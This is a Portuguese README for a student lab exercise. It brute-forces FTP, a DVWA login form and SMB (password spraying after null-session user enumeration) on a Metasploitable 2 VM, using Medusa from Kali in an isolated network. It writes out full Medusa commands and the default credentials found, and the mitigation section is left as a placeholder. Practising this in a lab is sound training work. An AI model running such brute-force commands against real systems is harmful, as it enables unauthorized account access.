# Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio da DIO em ambiente isolado (`host-only`).

## 1. Ambiente do Laboratório
* **Atacante:** Kali Linux — IP: `192.168.56.103`
* **Alvo:** Metasploitable 2 — IP: `192.168.56.102`
* **Rede:** VirtualBox *Host-Only*

## 2. Wordlists Utilizadas
* [`wordlists/usuarios.txt`](wordlists/usuarios.txt)
* [`wordlists/senhas.txt`](wordlists/senhas.txt)

## 3. Cenários de Teste

### 3.1. Força Bruta em FTP
* **Comando executado:** `medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp`
* **Validação de acesso:** `ftp 192.168.56.102` com credencial `msfadmin:msfadmin` (`230 Login successful.`)
* **Evidências:**
  
![Ataque Medusa FTP e validação](images/01-ftp-medusa-validacao.png)

### 3.2. Formulário Web (DVWA)
* **Configuração do DVWA:** `http://192.168.56.102/dvwa/login.php` (nível de segurança Low no Metasploitable 2)
* **Comando executado:** `medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6`
* **Validação de acesso:** Teste de força bruta no formulário de login do DVWA utilizando as wordlists `users.txt` e `pass.txt`.
* **Evidências:**
  
![Ataque Medusa em formulário web DVWA](images/02-dvwa-medusa.png)

### 3.3. Enumeração e Password Spraying em SMB
* **Enumeração de usuários:** Sessão nula via SMB (enum4linux / enumeração RID) contra 192.168.56.102 retornou usuários do domínio METASPLOITABLE, incluindo Administrator, nobody, root, daemon, bin e sys.
* **Comando de password spraying:** `medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50`
* **Validação de acesso:** Credencial válida msfadmin:msfadmin via SMB (smbnt) com [SUCCESS (ADMIN$ - Access Allowed)]
* **Evidências:**

![Enumeração de usuários SMB no Metasploitable 2](images/03-smb-enumeracao.png)
![Password spraying SMB no Metasploitable 2](images/04-smb-password-spraying.png)

## 4. Recomendações de Mitigação
* `PREENCHER`
